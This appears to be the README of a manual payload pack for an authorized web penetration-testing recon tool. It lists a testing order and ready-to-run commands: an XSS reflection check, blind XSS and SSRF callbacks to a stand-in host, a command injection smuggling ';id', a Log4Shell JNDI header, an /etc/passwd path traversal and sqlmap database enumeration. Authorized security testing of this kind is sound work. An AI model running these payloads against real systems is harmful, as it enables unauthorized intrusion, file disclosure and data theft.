# Manual payload pack

Curated for hands-on verification after recon. Payloads here are for manual
testing only; the scanner never auto-sends them. Replace placeholders:

- `CANARY` — your Collaborator/interactsh host or a host you control
- `MARKER` — unique string such as `rwhcanary7f3a`
- `TARGET` — authorized host
- `HOST` — authorized operator-selected test host; never use metadata endpoints without explicit approval

Automated corpus lives in `recon_wizard/payloads/` (loxs, BSD-3).
Full optional corpora:

```bash
export RECONWIZARD_LOXS_DIR=~/loxs/payloads
export RECONWIZARD_PENLIST_DIR=~/Penetration-List
```

`RECONWIZARD_PENLIST_DIR` is read-only at runtime because that repository has
no license; its files are never bundled.

## Order of manual testing

1. `params_*.txt` — pick parameters discovered by recon (`vuln_targets.txt`).
2. `html_injection.txt` — confirm raw `<h1>MARKER</h1>` reflection.
3. `xss_blind.txt` — blind XSS with Collaborator; confirm callback.
4. `ssrf.txt` — use only approved internal hosts; confirm via Collaborator or response evidence.
5. `command_injection.txt` — use harmless `id`/`whoami` checks only after approval; avoid time delays and callbacks.
6. `log4shell.txt` — JNDI to Collaborator; watch DNS/HTTP callbacks.
7. `graphql.txt` — introspection; POST to `/graphql`, `/gql`, `/api/graphql`.
8. `lfi` — use `recon_wizard/payloads/lfi.txt` or the loxs full corpus.

## Commands

```bash
# HTML injection / XSS reflection
curl -s "https://TARGET/page?q=<h1>MARKER</h1>" | grep -F "<h1>MARKER</h1>"

# Blind XSS
dalfox file vuln_urls.txt --blind YOUR.xss.ht

# SSRF (Collaborator)
curl -s "https://TARGET/fetch?url=http://CANARY/"

# Command injection (authorized, harmless marker)
curl -s "https://TARGET/ping?host=127.0.0.1;id"

# Log4Shell (Collaborator)
curl -s -H 'User-Agent: ${jndi:ldap://CANARY/a}' "https://TARGET/"

# GraphQL introspection
curl -s -X POST "https://TARGET/graphql" -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name}}}"}'

# SQLi manual
sqlmap -m vuln_urls.txt --batch --random-agent --level 3 --risk 2 --dbs

# LFI manual
curl -s "https://TARGET/download?file=../../../../etc/passwd" | grep 'root:x:0:0'
```

## Rules

- Only test assets you are authorized to test.
- Do not run `command_injection.txt` against production without written approval.
- A reflection is a candidate, not a finding. Confirm impact before reporting.
